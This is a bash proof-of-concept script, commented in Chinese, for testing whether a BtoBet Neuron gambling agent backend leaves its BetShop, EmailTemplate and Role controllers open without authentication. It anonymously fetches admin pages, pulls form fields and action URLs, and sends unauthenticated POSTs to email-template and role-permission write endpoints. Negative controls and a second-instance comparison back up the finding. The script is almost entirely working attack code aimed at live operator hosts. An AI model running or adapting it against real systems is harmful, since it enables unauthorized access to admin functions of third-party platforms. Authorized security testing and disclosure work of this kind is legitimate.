#!/usr/bin/env bash
# BtoBet Neuron 代理后台 agent.<operator-domain>
# BetShop / EmailTemplate / Role 控制器缺失 [Authorize] —— 匿名整页 + 写入口可达 判定脚本
# 用法: H=agent.example.com bash btobet_agent_unauth_betshop_emailtemplate_role.sh
#       H2=agent2.example.com 用于实例级对照（可选）
set -u
H="${H:-agent.example.com}"
H2="${H2:-}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
OUT="${OUT:-.}"
CURL="curl -sk --noproxy '*' -A $UA"

echo "[*] target = https://$H   (全程不带 Cookie / Authorization)"

echo
echo "[1] BetShop 控制器"
$CURL -o "$OUT/ag_betshop_quickbet.html" -w '    /BetShop/QuickBet      -> %{http_code} %{size_download}B\n' \
  "https://$H/BetShop/QuickBet"
grep -o '<title>[^<]*</title>' "$OUT/ag_betshop_quickbet.html" 2>/dev/null | head -1

echo
echo "[2] EmailTemplate 控制器（编辑页 = 写入口 schema）"
$CURL -o "$OUT/ag_email_edit.html" -w '    /EmailTemplate/Edit     -> %{http_code} %{size_download}B\n' \
  "https://$H/EmailTemplate/Edit"
grep -o '<title>[^<]*</title>' "$OUT/ag_email_edit.html" 2>/dev/null | head -1
grep -oE 'name="(ID|UserID|Name|EmailContent|LanguageID)"' "$OUT/ag_email_edit.html" 2>/dev/null | sort -u | head
grep -oE 'action="[^"]*"' "$OUT/ag_email_edit.html" 2>/dev/null | head -3

echo
echo "[3] Role 控制器"
$CURL -o "$OUT/ag_role_perms.html"   -w '    /Role/RolePermissions  -> %{http_code} %{size_download}B\n' \
  "https://$H/Role/RolePermissions?id=1"
$CURL -o "$OUT/ag_role_details.html" -w '    /Role/RoleDetails      -> %{http_code} %{size_download}B\n' \
  "https://$H/Role/RoleDetails?id=1"
grep -o '<title>[^<]*</title>' "$OUT/ag_role_perms.html" 2>/dev/null | head -1

echo
echo "[4] 写入口可达性（空体也要到达模型绑定层）"
$CURL -X POST "https://$H/EmailTemplate/Edit" \
  -H 'X-Requested-With: XMLHttpRequest' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data '' \
  -w '\n    POST /EmailTemplate/Edit        -> %{http_code} %{size_download}B\n' | tail -5

echo "    ---"
$CURL -X POST "https://$H/Role/RolePermissionsForm" \
  -H 'X-Requested-With: XMLHttpRequest' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'RoleID=999999999&RoleName=zzq-probe&PermissionsJson=[]' \
  -w '\n    POST /Role/RolePermissionsForm -> %{http_code} %{size_download}B\n' | tail -5
echo "    (期望 success:false —— 只证明到了业务层，不代表写入成功)"

echo
echo "[5] 阴性对照：随机路径必须是 500/约 3172B 应用 catch-all，不是 80KB 后台页"
RND="zzqrand$RANDOM"
$CURL -o "$OUT/ag_rand.html" -w "    /$RND -> %{http_code} %{size_download}B\n" "https://$H/$RND"
$CURL -o "$OUT/ag_adminlogs.html" -w '    /Admin/AdminLogs        -> %{http_code} %{size_download}B\n' \
  "https://$H/Admin/AdminLogs"
md5sum "$OUT/ag_rand.html" "$OUT/ag_adminlogs.html" 2>/dev/null

echo
echo "[6] 数据面边界（匿名上下文为空，取不到数据）"
$CURL -w '    GetLanguageTemplate -> %{http_code} %{size_download}B\n' \
  "https://$H/EmailTemplate/GetLanguageTemplate?languageId=1&emailTemplateTypeId=1"; echo
$CURL -w '    RoleInfo id=1 -> %{http_code} %{size_download}B\n' \
  "https://$H/Role/RoleInfo?id=1" -o "$OUT/roleinfo_1.html"
$CURL -w '    RoleInfo id=999999999 -> %{http_code} %{size_download}B\n' \
  "https://$H/Role/RoleInfo?id=999999999" -o "$OUT/roleinfo_big.html"
md5sum "$OUT/roleinfo_1.html" "$OUT/roleinfo_big.html" 2>/dev/null

if [ -n "$H2" ]; then
  echo
  echo "[7] 实例级对照：$H2 应被鉴权兜住"
  $CURL -o /dev/null -D - "https://$H2/EmailTemplate/Edit" \
    | grep -iE '^(HTTP/|location:)' | head -4
  $CURL -X POST -o /dev/null -w '    XHR POST -> %{http_code} %{size_download}B\n' \
    "https://$H2/EmailTemplate/Edit" -H 'X-Requested-With: XMLHttpRequest' --data ''
fi

echo
echo "[*] 判定：1)~3) 均 200 且 title 为业务页 + 4) 到达模型绑定 + 5) 随机路径不是同体"
echo "        => 该实例控制器缺失 [Authorize]（整页 + 写入口均匿名可达）"